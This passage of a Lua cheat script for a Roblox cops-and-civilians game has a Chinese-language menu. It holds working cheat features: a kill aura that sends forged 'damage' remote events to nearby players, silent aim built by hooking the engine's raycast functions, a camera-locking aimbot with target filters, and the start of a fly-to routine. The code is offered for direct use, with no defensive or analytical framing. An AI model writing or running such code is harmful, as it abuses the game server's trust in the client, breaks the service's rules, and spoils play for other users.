            return team.Name == "Civilian"
        end

        return true
    end

    local function isInCombat(player)
        if not player then return false end
        if player:GetAttribute("CombatMode") then
            return true
        end
        if player:GetAttribute("Pursuit") then
            return true
        end
        return false
    end

    local function canAttack(player)
        if not player then return false end
        if player == LocalPlayer then return false end
        if getHealth(player) <= 0 then return false end
        if player:GetAttribute("Arrested") then return false end
        if CHECK_CORPSES and isCorpse(player.Character) then return false end
        if CHECK_COMBAT then
            if not isInCombat(player) then return false end
        end
        if WALL_CHECK then
            local visPart = getVisiblePart(player.Character)
            if not visPart then return false end
        end

        return true
    end

    local lastAttack          = 0
    local heartbeatConnection = nil

    local function attackTarget(targetData)
        if not targetData then return end
        local myChar = LocalPlayer.Character
        if not myChar then return end
        local myRoot = myChar:FindFirstChild("HumanoidRootPart")
        if not myRoot then return end
        local myPos = myRoot.Position

        local char   = targetData.player and targetData.player.Character
        local head   = char and char:FindFirstChild("Head")
        local aimPos = nil
        local partName = "Head"

        if WALL_CHECK and char then

            local visPart = getVisiblePart(char)
            if visPart then
                aimPos = visPart.Position
                partName = visPart.Name
            end
        end

        if not aimPos then
            aimPos = head and head.Position or targetData.pos
            partName = "Head"
        end

        local attackData = {
            bodyParts = {{partName, 1}},
            shotCode = {
                myPos,
                (aimPos - myPos).Unit
            },
            pos = aimPos,
            target = targetData.player,
            damageFactor = DAMAGE_FACTOR,
            bulletProofTool = false
        }
        pcall(function()
            RemoteEvent:FireServer("damage", attackData)
        end)
    end

    local function onHeartbeat(deltaTime)
        if not IS_ENABLED then return end
        local now = tick()
        if now - lastAttack < INTERVAL then return end
        local myChar = LocalPlayer.Character
        if not myChar or not myChar.Parent then return end
        local myRoot = myChar:FindFirstChild("HumanoidRootPart")
        if not myRoot then return end
        local myPos = myRoot.Position

        local candidates = {}
        for _, player in ipairs(Players:GetPlayers()) do
            if player ~= LocalPlayer then
                if isTargetAllowed(player) and canAttack(player) then
                    local targetRoot = getRootPart(player)
                    if targetRoot then
                        local targetPos = targetRoot.Position
                        local dist      = (myPos - targetPos).Magnitude
                        if dist <= RANGE then
                            table.insert(candidates, {
                                player = player,
                                pos = targetPos,
                                distance = dist
                            })
                        end
                    end
                end
            end
        end

        if #candidates > 0 then

            table.sort(candidates, function(a, b)
                return a.distance < b.distance
            end)

            local count = math.min(MAX_TARGETS, #candidates)
            for i = 1, count do
                attackTarget(candidates[i])
            end
            lastAttack = now
        end
    end

    safe("w",function() return sec_T4:AddToggle{"杀戮光环",false,function(Value)
            IS_ENABLED = Value
            if Value then
                if not heartbeatConnection then
                    heartbeatConnection = RunService.Heartbeat:Connect(onHeartbeat)
                end
            else
                if heartbeatConnection then
                    heartbeatConnection:Disconnect()
                    heartbeatConnection = nil
                end
            end
        end} end)
    safe("w",function() return sec_T4:AddToggle{"只攻击警察",false,function(Value)
            ONLY_POLICE = Value
            if Value then
                ONLY_CIVILIAN = false
            end
        end} end)
    safe("w",function() return sec_T4:AddToggle{"只攻击平民",false,function(Value)
            ONLY_CIVILIAN = Value
            if Value then
                ONLY_POLICE = false
            end
        end} end)
    safe("w",function() return sec_T4:AddToggle{"战斗检测",false,function(Value)
            CHECK_COMBAT = Value
        end} end)
    safe("w",function() return sec_T4:AddToggle{"活体检测",false,function(Value)
            CHECK_CORPSES = Value
        end} end)
    safe("w",function() return sec_T4:AddToggle{"墙壁检测",false,function(Value)
            WALL_CHECK = Value
        end} end)
    safe("w",function() return sec_T4:AddSlider{"攻击范围",10,500,50,function(Value)
            RANGE = Value
        end} end)
    safe("w",function() return sec_T4:AddSlider{"多目标攻击",1,5,1,function(Value)
            MAX_TARGETS = math.floor(Value)
        end} end)
    LocalPlayer.CharacterAdded:Connect(function()
        lastAttack = 0
    end)

    if IS_ENABLED then
        heartbeatConnection = RunService.Heartbeat:Connect(onHeartbeat)
    end
end)
    QQYTab:AddSeparator()
run = function(func) func() end
run(function()
    local Players           = game:GetService("Players")
    local LocalPlayer       = Players.LocalPlayer
    local Camera            = workspace.CurrentCamera
    local UserInputService  = game:GetService("UserInputService")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local RunService        = game:GetService("RunService")
    local CONFIG = {
        Enabled = false,
        FOV = 360,
        MaxDistance = 300,
        AimPart = "Head",
        ShowFOV = true,
        Color = "红色",
        FOVThickness = 2,
        CombatCheck = false,
        OnlyPolice = false,
        OnlyCivilian = false,
        WallCheck = false,
        CheckCorpses = false,
        IncludeNpc = false,
    }

    local ColorMap = {
        ["红色"] = Color3.fromRGB(255, 0, 0),
        ["黄色"] = Color3.fromRGB(255, 255, 0),
        ["绿色"] = Color3.fromRGB(0, 255, 0),
        ["蓝色"] = Color3.fromRGB(0, 150, 255),
        ["紫色"] = Color3.fromRGB(150, 0, 255),
        ["白色"] = Color3.fromRGB(255, 255, 255),
        ["黑色"] = Color3.fromRGB(0, 0, 0),
        ["彩虹色"] = Color3.fromRGB(255, 0, 0)
    }

    local function GetColor()
        if CONFIG.Color == "彩虹色" then
            local hue = (tick() % 5) / 5
            return Color3.fromHSV(hue, 1, 1)
        else
            return ColorMap[CONFIG.Color] or Color3.fromRGB(255, 0, 0)
        end
    end

    local FOVring = Drawing.new("Circle")
    FOVring.Visible = false
    FOVring.Thickness = CONFIG.FOVThickness
    FOVring.Color = GetColor()
    FOVring.Filled = false
    FOVring.Radius = CONFIG.FOV
    FOVring.NumSides = 64
    FOVring.Position = Vector2.new(Camera.ViewportSize.X / 2, Camera.ViewportSize.Y / 2)

    local function UpdateFOV()
        local center = Vector2.new(Camera.ViewportSize.X / 2, Camera.ViewportSize.Y / 2)
        FOVring.Position = center
        FOVring.Radius = CONFIG.FOV
        FOVring.Thickness = CONFIG.FOVThickness
        FOVring.Color = GetColor()
        FOVring.Visible = CONFIG.ShowFOV and CONFIG.Enabled
    end

    local function IsEnemyInCombat(player)
        if not CONFIG.CombatCheck then return true end
        if not player then return false end
        local character = player.Character
        if not character then return false end
        if player:GetAttribute("CombatMode") then
            return true
        end

        if player:GetAttribute("Pursuit") then
            return true
        end

        return false
    end

    local function IsTargetAllowed(player)
        if not CONFIG.OnlyPolice and not CONFIG.OnlyCivilian then
            return true
        end

        local team = player.Team
        if not team then return false end
        local teamName = team.Name
        if CONFIG.OnlyPolice and CONFIG.OnlyCivilian then
            return teamName == "Police" or teamName == "Civilian"
        elseif CONFIG.OnlyPolice then
            return teamName == "Police"
        elseif CONFIG.OnlyCivilian then
            return teamName == "Civilian"
        end

        return true
    end

    local function IsAlive(player)
        if not player then return false end
        local character = player.Character
        if not character then return false end
        local hum = character:FindFirstChild("Humanoid")
        if not hum then return false end
        if hum.Health <= 0 then return false end
        return true
    end

    local function IsCorpse(character)
        if not character then return false end
        local humanoid = character:FindFirstChildOfClass("Humanoid")
        if humanoid then
            if humanoid.Health <= 0 then
                return true
            end
        end
        return false
    end

    local function rayVisible(targetPart)
        if not targetPart then return false end
        local origin    = Camera.CFrame.Position
        local dir       = targetPart.Position - origin
        local rayParams = RaycastParams.new()
        rayParams.FilterDescendantsInstances = {LocalPlayer.Character, Camera}
        rayParams.FilterType = Enum.RaycastFilterType.Exclude
        rayParams.IgnoreWater = true
        local hit = workspace:Raycast(origin, dir, rayParams)
        if hit and hit.Instance then
            return hit.Instance:IsDescendantOf(targetPart.Parent)
        end
        return true
    end

    local VISIBILITY_PARTS = {
        "Head",
        "UpperTorso", "Torso", "LowerTorso",
        "LeftUpperArm", "RightUpperArm",
        "LeftLowerArm", "RightLowerArm",
        "LeftUpperLeg", "RightUpperLeg",
        "LeftLowerLeg", "RightLowerLeg"
    }

    local function hasVisiblePart(character)
        if not character then return false end
        for _, name in ipairs(VISIBILITY_PARTS) do
            local part = character:FindFirstChild(name)
            if part and rayVisible(part) then
                return true
            end
        end
        return false
    end

    local function getBestTarget()
        if not Camera or not Camera.ViewportSize then return nil end
        local best     = nil
        local bestFOV  = CONFIG.FOV
        local mousePos = Vector2.new(Camera.ViewportSize.X / 2, Camera.ViewportSize.Y / 2)

        local candidates = {}
        local playerChars = {}

        for _, player in pairs(Players:GetPlayers()) do
            if player ~= LocalPlayer then
                local char = player.Character
                if char then
                    playerChars[char] = true
                    table.insert(candidates, {
                        character = char,
                        player = player,
                    })
                end
            end
        end

        if CONFIG.IncludeNpc then
            for _, model in pairs(workspace:GetChildren()) do
                if model:IsA("Model") and not playerChars[model] then
                    local hum = model:FindFirstChildOfClass("Humanoid")
                    if hum then
                        table.insert(candidates, {
                            character = model,
                            player = nil,
                        })
                    end
                end
            end
        end

        for _, cand in ipairs(candidates) do
            local character = cand.character
            local player    = cand.player

            local hum = character:FindFirstChildOfClass("Humanoid")
            if not hum or hum.Health <= 0 then continue end
            if CONFIG.CheckCorpses and IsCorpse(character) then continue end

            if player then
                if not IsTargetAllowed(player) then continue end
                if not IsEnemyInCombat(player) then continue end
            end

            if CONFIG.WallCheck and not hasVisiblePart(character) then continue end

            local targetPart = character:FindFirstChild(CONFIG.AimPart)
            if not targetPart then
                targetPart = character:FindFirstChild("HumanoidRootPart")
            end
            if not targetPart then continue end

            local pos  = targetPart.Position
            local dist = (pos - Camera.CFrame.Position).Magnitude
            if dist > CONFIG.MaxDistance then continue end

            local screenPos, onScreen = Camera:WorldToScreenPoint(pos)
            if not onScreen or screenPos.Z < 0 then continue end

            local fov = (Vector2.new(screenPos.X, screenPos.Y) - mousePos).Magnitude
            if fov < bestFOV then
                bestFOV = fov
                best = pos
            end
        end

        return best
    end

    local function findVU25()
        if _G.v_u_25 then return _G.v_u_25 end
        local env = getfenv()
        if env.v_u_25 then return env.v_u_25 end
        local modules = ReplicatedStorage:FindFirstChild(S_MODS)
        if modules then
            local algo = modules:FindFirstChild("Algorithms")
            if algo then
                local success, result = pcall(require, algo)
                if success and result then return result end
            end
        end
        for i = 1, 100 do
            local name, value = debug.getupvalue(function() end, i)
            if name == "v_u_25" or name == "v25" then
                return value
            end
        end
        return nil
    end

    local v_u_25 = findVU25()
    if v_u_25 and v_u_25.raycastVisible then
        local oldRaycast = v_u_25.raycastVisible
        v_u_25.raycastVisible = function(origin, direction, params)
            if CONFIG.Enabled and origin and direction then
                local isMyWeapon = false
                if LocalPlayer.Character then
                    local root = LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
                    if root and (origin - root.Position).Magnitude < 15 then
                        isMyWeapon = true
                    end
                end
                if isMyWeapon then
                    local target = getBestTarget()
                    if target then
                        local newDir = (target - origin).Unit * direction.Magnitude
                        return oldRaycast(origin, newDir, params)
                    end
                end
            end
            return oldRaycast(origin, direction, params)
        end
    end

    pcall(function()
        if workspace.Raycast then
            local oldRaycast = workspace.Raycast
            workspace.Raycast = function(origin, direction, params)
                if CONFIG.Enabled and origin and direction then
                    local isMyWeapon = false
                    if LocalPlayer.Character then
                        local root = LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
                        if root and (origin - root.Position).Magnitude < 15 then
                            isMyWeapon = true
                        end
                    end
                    if isMyWeapon then
                        local target = getBestTarget()
                        if target then
                            local newDir = (target - origin).Unit * direction.Magnitude
                            return oldRaycast(origin, newDir, params)
                        end
                    end
                end
                return oldRaycast(origin, direction, params)
            end
        end
    end)

    pcall(function()
        if workspace.FindPartOnRay then
            local oldFind = workspace.FindPartOnRay
            workspace.FindPartOnRay = function(ray, ignoreList)
                if CONFIG.Enabled and ray then
                    local isMyWeapon = false
                    local origin     = ray.Origin
                    if LocalPlayer.Character then
                        local root = LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
                        if root and (origin - root.Position).Magnitude < 15 then
                            isMyWeapon = true
                        end
                    end
                    if isMyWeapon then
                        local target = getBestTarget()
                        if target then
                            local newDir = (target - origin).Unit * ray.Direction.Magnitude
                            local newRay = Ray.new(origin, newDir)
                            return oldFind(newRay, ignoreList)
                        end
                    end
                end
                return oldFind(ray, ignoreList)
            end
        end
    end)

    RunService.RenderStepped:Connect(UpdateFOV)
    safe("w",function() return sec_T4:AddToggle{"启用子弹追踪",false,function(state)
            CONFIG.Enabled = state
            UpdateFOV()
        end} end)
    safe("w",function() return sec_T4:AddToggle{"NPC追踪",false,function(state)
            CONFIG.IncludeNpc = state
        end} end)
    safe("w",function() return sec_T4:AddToggle{"战斗检测",false,function(state)
            CONFIG.CombatCheck = state
        end} end)
    safe("w",function() return sec_T4:AddToggle{"活体检测",false,function(state)
            CONFIG.CheckCorpses = state
        end} end)
    safe("w",function() return sec_T4:AddToggle{"墙壁检测",false,function(state)
            CONFIG.WallCheck = state
        end} end)
    safe("w",function() return sec_T4:AddToggle{"只追踪警察",false,function(state)
            CONFIG.OnlyPolice = state
        end} end)
    safe("w",function() return sec_T4:AddToggle{"只追踪平民",false,function(state)
            CONFIG.OnlyCivilian = state
        end} end)
    safe("w",function() return sec_T4:AddToggle{"显示FOV圈",false,function(state)
            CONFIG.ShowFOV = state
            UpdateFOV()
        end} end)
    safe("w",function() return sec_T4:AddSlider{"子追范围(FOV)",30,500,360,function(value)
            CONFIG.FOV = value
            UpdateFOV()
        end} end)
    safe("w",function() return sec_T4:AddSlider{"子追距离",50,800,300,function(value)
            CONFIG.MaxDistance = value
        end} end)
    safe("w",function() return sec_T4:AddSlider{"FOV圈厚度",1,5,2,function(value)
            CONFIG.FOVThickness = value
            UpdateFOV()
        end} end)
    safe("w",function() return sec_T4:AddDropdown{Name="子追部位",Options={"头部 (Head)", "身体 (HumanoidRootPart)"},Default="",Multi=false,Callback=function(value)
            if value == "头部 (Head)" then
                CONFIG.AimPart = "Head"
            elseif value == "身体 (HumanoidRootPart)" then
                CONFIG.AimPart = "HumanoidRootPart"
            end
        end} end)
    safe("w",function() return sec_T4:AddDropdown{Name="颜色选择",Options={"红色", "黄色", "绿色", "蓝色", "紫色", "白色", "黑色", "彩虹色"},Default="红色",Multi=false,Callback=function(value)
            CONFIG.Color = value
            UpdateFOV()
        end} end)
end)
end
do
local tab_T5 = safe("tab",function() return Window:AddTab{"自瞄","grid"} end)
local sec_T5 = tab_T5 and safe("sec",function() return tab_T5:AddSection("自瞄") end)
local about = sec_T5 or ({})
local run = function(func) func() end
run(function()
    local Players    = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local Teams      = game:GetService("Teams")
    local plr        = Players.LocalPlayer
    local Cam        = workspace.CurrentCamera

    local Settings = {
        Aimbot = false,
        Prediction = false,
        TeamCheck = false,
        WallCheck = false,
        ShowFOV = false,
        ShowCrosshair = false,
        ShowTraceLine = false,
        CheckCorpses = false,
        FriendCheck = false,
        OnlyPolice = false,
        OnlyCivilian = false,
        CombatCheck = false,
        NPCTarget = false,
        FOV = 50,
        Smoothness = 1,
        TargetMode = "准心最近",
        TargetPart = "头",
        Color = "红色",
        FOVThickness = 2
    }

    local ColorMap = {
        ["红色"] = Color3.fromRGB(255, 0, 0),
        ["黄色"] = Color3.fromRGB(255, 255, 0),
        ["绿色"] = Color3.fromRGB(0, 255, 0),
        ["蓝色"] = Color3.fromRGB(0, 150, 255),
        ["紫色"] = Color3.fromRGB(150, 0, 255),
        ["白色"] = Color3.fromRGB(255, 255, 255),
        ["黑色"] = Color3.fromRGB(0, 0, 0),
        ["彩虹色"] = Color3.fromRGB(255, 0, 0)
    }

    local function GetColor()
        if Settings.Color == "彩虹色" then
            local hue = (tick() % 5) / 5
            return Color3.fromHSV(hue, 1, 1)
        else
            return ColorMap[Settings.Color] or Color3.fromRGB(255, 0, 0)
        end
    end

    local FOVring = Drawing.new("Circle")
    FOVring.Visible = false
    FOVring.Thickness = Settings.FOVThickness
    FOVring.Color = GetColor()
    FOVring.Filled = false
    FOVring.Radius = Settings.FOV
    FOVring.NumSides = 64
    FOVring.Position = Vector2.new(Cam.ViewportSize.X / 2, Cam.ViewportSize.Y / 2)

    local function UpdateFOV()
        local center = Vector2.new(Cam.ViewportSize.X / 2, Cam.ViewportSize.Y / 2)
        FOVring.Position = center
        FOVring.Radius = Settings.FOV
        FOVring.Thickness = Settings.FOVThickness
        FOVring.Color = GetColor()
        FOVring.Visible = Settings.ShowFOV and Settings.Aimbot
    end

    local Crosshair = {
        Top = Drawing.new("Line"),
        Bottom = Drawing.new("Line"),
        Left = Drawing.new("Line"),
        Right = Drawing.new("Line"),
        Center = Drawing.new("Line")
    }

    local crosshairSize = 15
    local gap           = 5
    for _, line in pairs(Crosshair) do
        line.Visible = false
        line.Color = GetColor()
        line.Thickness = 2
        line.Transparency = 1
    end

    local function UpdateCrosshair()
        local center = Vector2.new(Cam.ViewportSize.X / 2, Cam.ViewportSize.Y / 2)
        local color  = GetColor()
        Crosshair.Top.From = Vector2.new(center.X, center.Y - gap)
        Crosshair.Top.To = Vector2.new(center.X, center.Y - gap - crosshairSize)
        Crosshair.Top.Color = color
        Crosshair.Top.Visible = Settings.ShowCrosshair
        Crosshair.Bottom.From = Vector2.new(center.X, center.Y + gap)
        Crosshair.Bottom.To = Vector2.new(center.X, center.Y + gap + crosshairSize)
        Crosshair.Bottom.Color = color
        Crosshair.Bottom.Visible = Settings.ShowCrosshair
        Crosshair.Left.From = Vector2.new(center.X - gap, center.Y)
        Crosshair.Left.To = Vector2.new(center.X - gap - crosshairSize, center.Y)
        Crosshair.Left.Color = color
        Crosshair.Left.Visible = Settings.ShowCrosshair
        Crosshair.Right.From = Vector2.new(center.X + gap, center.Y)
        Crosshair.Right.To = Vector2.new(center.X + gap + crosshairSize, center.Y)
        Crosshair.Right.Color = color
        Crosshair.Right.Visible = Settings.ShowCrosshair
        Crosshair.Center.From = Vector2.new(center.X - 2, center.Y)
        Crosshair.Center.To = Vector2.new(center.X + 2, center.Y)
        Crosshair.Center.Color = color
        Crosshair.Center.Visible = Settings.ShowCrosshair
    end

    local TraceLine = Drawing.new("Line")
    TraceLine.Visible = false
    TraceLine.Thickness = 2
    TraceLine.Color = GetColor()
    TraceLine.Transparency = 0.5

    local function UpdateTraceLine(targetPos)
        if Settings.ShowTraceLine and targetPos and Settings.Aimbot then
            local center = Vector2.new(Cam.ViewportSize.X / 2, Cam.ViewportSize.Y / 2)
            TraceLine.From = center
            TraceLine.To = Vector2.new(targetPos.X, targetPos.Y)
            TraceLine.Color = GetColor()
            TraceLine.Visible = true
        else
            TraceLine.Visible = false
        end
    end

    local function IsCorpse(character)
        local humanoid = character:FindFirstChildOfClass("Humanoid")
        if humanoid then
            if humanoid.Health <= 0 then
                return true
            end
        end
        return false
    end

    local function IsFriend(player)
        if not Settings.FriendCheck then return false end
        if player == plr then return false end
        if player.IsFriendsWith then
            return player:IsFriendsWith(plr.UserId)
        end
        return false
    end

    local function IsEnemyInCombat(player)
        if not Settings.CombatCheck then return true end
        if not player then return false end
        if player:GetAttribute("CombatMode") then return true end
        if player:GetAttribute("Pursuit") then return true end
        return false
    end

    local function IsTargetAllowed(player)
        if not Settings.OnlyPolice and not Settings.OnlyCivilian then
            return true
        end
        local team = player.Team
        if not team then return false end
        local teamName = team.Name
        if Settings.OnlyPolice and Settings.OnlyCivilian then
            return teamName == "Police" or teamName == "Civilian"
        elseif Settings.OnlyPolice then
            return teamName == "Police"
        elseif Settings.OnlyCivilian then
            return teamName == "Civilian"
        end
        return true
    end

    local PartMap = {
        ["头"] = {"Head"},
        ["胸"] = {"UpperTorso", "Torso"},
        ["左手"] = {"LeftHand", "Left Arm"},
        ["右手"] = {"RightHand", "Right Arm"},
        ["左腿"] = {"LeftFoot", "Left Leg"},
        ["右腿"] = {"RightFoot", "Right Leg"}
    }

    local function GetTargetPart(char)
        local parts = PartMap[Settings.TargetPart]
        for _, pName in ipairs(parts) do
            local p = char:FindFirstChild(pName)
            if p then return p end
        end
        return char:FindFirstChild("HumanoidRootPart")
    end

    local function IsVisible(targetPart)
        if not Settings.WallCheck then return true end
        local origin    = Cam.CFrame.Position
        local dir       = targetPart.Position - origin
        local rayParams = RaycastParams.new()
        rayParams.FilterDescendantsInstances = {plr.Character, Cam}
        rayParams.FilterType = Enum.RaycastFilterType.Exclude
        rayParams.IgnoreWater = true
        local hit = workspace:Raycast(origin, dir, rayParams)
        if hit and hit.Instance then
            if hit.Instance:IsDescendantOf(targetPart.Parent) then
                return true
            end
            return false
        end
        return true
    end

    local lastScanTime = 0
    local scanInterval = 0.5
    local cachedNPCs = {}

    local function getNPCs()
        local now = tick()
        if now - lastScanTime < scanInterval then
            return cachedNPCs
        end
        lastScanTime = now
        cachedNPCs = {}
        for _, obj in ipairs(workspace:GetDescendants()) do
            if obj:IsA("Model") and obj:FindFirstChildOfClass("Humanoid") then
                local player = Players:GetPlayerFromCharacter(obj)
                if not player and obj ~= plr.Character then
                    table.insert(cachedNPCs, obj)
                end
            end
        end
        return cachedNPCs
    end

    local function isAlive(npc)
        if not Settings.CheckCorpses then return true end
        local humanoid = npc:FindFirstChildOfClass("Humanoid")
        return humanoid and humanoid.Health > 0
    end

    local npcPartMap = {
        ["头"] = "Head",
        ["胸"] = "UpperTorso",
        ["左手"] = "LeftHand",
        ["右手"] = "RightHand",
        ["左腿"] = "LeftFoot",
        ["右腿"] = "RightFoot"
    }

    local function getAimPart(npc)
        local partName = npcPartMap[Settings.TargetPart] or "Head"
        local part = npc:FindFirstChild(partName)
        if not part then
            part = npc:FindFirstChild("Head") or npc:FindFirstChild("HumanoidRootPart")
        end
        return part
    end

    local function GetNPCBestTarget()
        local bestTarget   = nil
        local bestValue    = math.huge
        local screenCenter = Vector2.new(Cam.ViewportSize.X / 2, Cam.ViewportSize.Y / 2)

        for _, npc in ipairs(getNPCs()) do
            if not isAlive(npc) then continue end

            local tPart = getAimPart(npc)
            local root  = npc:FindFirstChild("HumanoidRootPart")
            if not tPart or not root then continue end

            local pos, onScreen = Cam:WorldToViewportPoint(tPart.Position)
            if not onScreen then continue end

            local distToMouse = (Vector2.new(pos.X, pos.Y) - screenCenter).Magnitude
            if distToMouse > Settings.FOV then continue end
            if not IsVisible(tPart) then continue end

            if Settings.TargetMode == "准心最近" then
                if distToMouse < bestValue then
                    bestValue = distToMouse
                    bestTarget = {Player = nil, Part = tPart, Position = pos, IsNPC = true}
                end
            elseif Settings.TargetMode == "距离最近" then
                local distToPlayer = (plr.Character and plr.Character:FindFirstChild("HumanoidRootPart")
                    and (plr.Character.HumanoidRootPart.Position - root.Position).Magnitude) or math.huge
                if distToPlayer < bestValue then
                    bestValue = distToPlayer
                    bestTarget = {Player = nil, Part = tPart, Position = pos, IsNPC = true}
                end
            elseif Settings.TargetMode == "血量最低" then
                local hum = npc:FindFirstChildOfClass("Humanoid")
                local hp = hum and hum.Health or math.huge
                if hp < bestValue then
                    bestValue = hp
                    bestTarget = {Player = nil, Part = tPart, Position = pos, IsNPC = true}
                end
            end
        end

        return bestTarget
    end

    local function GetBestTarget()
        local bestTarget   = nil
        local bestValue    = math.huge
        local screenCenter = Vector2.new(Cam.ViewportSize.X / 2, Cam.ViewportSize.Y / 2)

        for _, p in ipairs(Players:GetPlayers()) do
            if p == plr then continue end
            if Settings.FriendCheck and IsFriend(p) then continue end
            if Settings.TeamCheck and plr.Team ~= nil and p.Team == plr.Team then continue end
            if not IsTargetAllowed(p) then continue end
            if not IsEnemyInCombat(p) then continue end
            local char = p.Character
            if not char then continue end
            if Settings.CheckCorpses and IsCorpse(char) then continue end
            local hum   = char:FindFirstChildOfClass("Humanoid")
            local root  = char:FindFirstChild("HumanoidRootPart")
            local tPart = GetTargetPart(char)
            if hum and hum.Health > 0 and root and tPart then
                local pos, onScreen = Cam:WorldToViewportPoint(tPart.Position)
                if not onScreen then continue end
                local distToMouse = (Vector2.new(pos.X, pos.Y) - screenCenter).Magnitude
                if distToMouse <= Settings.FOV then
                    if not IsVisible(tPart) then continue end
                    if Settings.TargetMode == "准心最近" then
                        if distToMouse < bestValue then
                            bestValue = distToMouse
                            bestTarget = {Player = p, Part = tPart, Position = pos}
                        end
                    elseif Settings.TargetMode == "距离最近" then
                        local distToPlayer = (plr.Character and plr.Character:FindFirstChild("HumanoidRootPart")
                            and (plr.Character.HumanoidRootPart.Position - root.Position).Magnitude) or math.huge
                        if distToPlayer < bestValue then
                            bestValue = distToPlayer
                            bestTarget = {Player = p, Part = tPart, Position = pos}
                        end
                    elseif Settings.TargetMode == "血量最低" then
                        if hum.Health < bestValue then
                            bestValue = hum.Health
                            bestTarget = {Player = p, Part = tPart, Position = pos}
                        end
                    end
                end
            end
        end

        if Settings.NPCTarget then
            local npcTarget = GetNPCBestTarget()
            if npcTarget then
                if not bestTarget then
                    bestTarget = npcTarget
                else
                    if Settings.TargetMode == "准心最近" then
                        local npcDist = (Vector2.new(npcTarget.Position.X, npcTarget.Position.Y) - screenCenter).Magnitude
                        if npcDist < bestValue then
                            bestTarget = npcTarget
                        end
                    end

                end
            end
        end

        return bestTarget
    end

    RunService.RenderStepped:Connect(function(dt)
        UpdateFOV()
        UpdateCrosshair()

        if Settings.Color == "彩虹色" then
            local color = GetColor()
            FOVring.Color = color
            for _, line in pairs(Crosshair) do
                line.Color = color
            end
            TraceLine.Color = color
        end

        if Settings.Aimbot then
            local targetData = GetBestTarget()
            if targetData then
                UpdateTraceLine(targetData.Position)
                local targetPos = targetData.Part.Position
                if Settings.Prediction then
                    local velocity = targetData.Part.AssemblyLinearVelocity
                    targetPos = targetPos + (velocity * dt * 1.5)
                end
                local targetCFrame = CFrame.new(Cam.CFrame.Position, targetPos)
                if Settings.Smoothness >= 1 then
                    Cam.CFrame = targetCFrame
                else
                    Cam.CFrame = Cam.CFrame:Lerp(targetCFrame, Settings.Smoothness)
                end
            else
                TraceLine.Visible = false
            end
        else
            TraceLine.Visible = false
        end
    end)

    safe("w",function() return sec_T5:AddToggle{"开启/关闭自瞄",false,function(v)
            Settings.Aimbot = v
            if not v then
                TraceLine.Visible = false
                FOVring.Visible = false
            else
                UpdateFOV()
            end
        end} end)

    safe("w",function() return sec_T5:AddToggle{"NPC自瞄",false,function(v)
            Settings.NPCTarget = v
        end} end)

    safe("w",function() return sec_T5:AddToggle{"显示Fov圈",false,function(v)
            Settings.ShowFOV = v
            UpdateFOV()
        end} end)

    safe("w",function() return sec_T5:AddToggle{"显示准心",false,function(v)
            Settings.ShowCrosshair = v
            UpdateCrosshair()
        end} end)

    safe("w",function() return sec_T5:AddToggle{"显示追踪线",false,function(v)
            Settings.ShowTraceLine = v
            if not v then
                TraceLine.Visible = false
            end
        end} end)

    safe("w",function() return sec_T5:AddToggle{"队伍检测",false,function(v)
            Settings.TeamCheck = v
        end} end)

    safe("w",function() return sec_T5:AddToggle{"好友检测",false,function(v)
            Settings.FriendCheck = v
        end} end)

    safe("w",function() return sec_T5:AddToggle{"活体检测",false,function(v)
            Settings.CheckCorpses = v
        end} end)

    safe("w",function() return sec_T5:AddToggle{"墙壁检测",false,function(v)
            Settings.WallCheck = v
        end} end)

    safe("w",function() return sec_T5:AddToggle{"预判自瞄",false,function(v)
            Settings.Prediction = v
        end} end)

    safe("w",function() return sec_T5:AddToggle{"只自瞄警察",false,function(v)
            Settings.OnlyPolice = v
        end} end)

    safe("w",function() return sec_T5:AddToggle{"只自瞄平民",false,function(v)
            Settings.OnlyCivilian = v
        end} end)

    safe("w",function() return sec_T5:AddToggle{"战斗检测",false,function(v)
            Settings.CombatCheck = v
        end} end)

    safe("w",function() return sec_T5:AddDropdown{Name="优先锁定模式",Options={"准心最近", "距离最近", "血量最低"},Default="准心最近",Multi=false,Callback=function(v)
            Settings.TargetMode = v
        end} end)

    safe("w",function() return sec_T5:AddDropdown{Name="瞄准身体部位",Options={"头", "胸", "左手", "右手", "左腿", "右腿"},Default="头",Multi=false,Callback=function(v)
            Settings.TargetPart = v
        end} end)

    safe("w",function() return sec_T5:AddSlider{"Fov圈大小",1,500,50,function(v)
            Settings.FOV = v
            UpdateFOV()
        end} end)

    safe("w",function() return sec_T5:AddSlider{"自瞄平滑度",1,10,10,function(v)
            Settings.Smoothness = v / 10
        end} end)

    safe("w",function() return sec_T5:AddSlider{"Fov圈厚度",1,5,2,function(v)
            Settings.FOVThickness = v
            UpdateFOV()
        end} end)

    safe("w",function() return sec_T5:AddDropdown{Name="颜色选择",Options={"红色", "黄色", "绿色", "蓝色", "紫色", "白色", "黑色", "彩虹色"},Default="红色",Multi=false,Callback=function(v)
            Settings.Color = v
            UpdateFOV()
            UpdateCrosshair()
            if Settings.ShowTraceLine then
                TraceLine.Color = GetColor()
            end
        end} end)
end)

end
do
local tab_T6 = safe("tab",function() return Window:AddTab{"逃犯","grid"} end)
local sec_T6 = tab_T6 and safe("sec",function() return tab_T6:AddSection("逃犯") end)
local about = sec_T6 or ({})
run = function(func) func() end

run(function()
    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    if _G.FlyTo then return end

    local flightConfig = {
        active      = false,
        speed       = 100000,
        maxStepSize = 100,
        hrp         = nil,
        hum         = nil,
        connection  = nil,
    }

    local function stopFly()
        flightConfig.active = false
        if flightConfig.connection then
            flightConfig.connection:Disconnect()
            flightConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum  = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startFlyTo(targetPos)
        if flightConfig.active then
            stopFly()
        end
        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        flightConfig.hrp = hrp
        flightConfig.hum = hum
        flightConfig.active = true
        hum.PlatformStand = true

        flightConfig.connection = RunService.Heartbeat:Connect(function()
            if not flightConfig.active then return end
            if not hrp or not hrp.Parent then
                stopFly()
                return
            end
            local currentPos = hrp.Position
            local remaining  = targetPos - currentPos
            local distance   = remaining.Magnitude
            if distance < 2 then
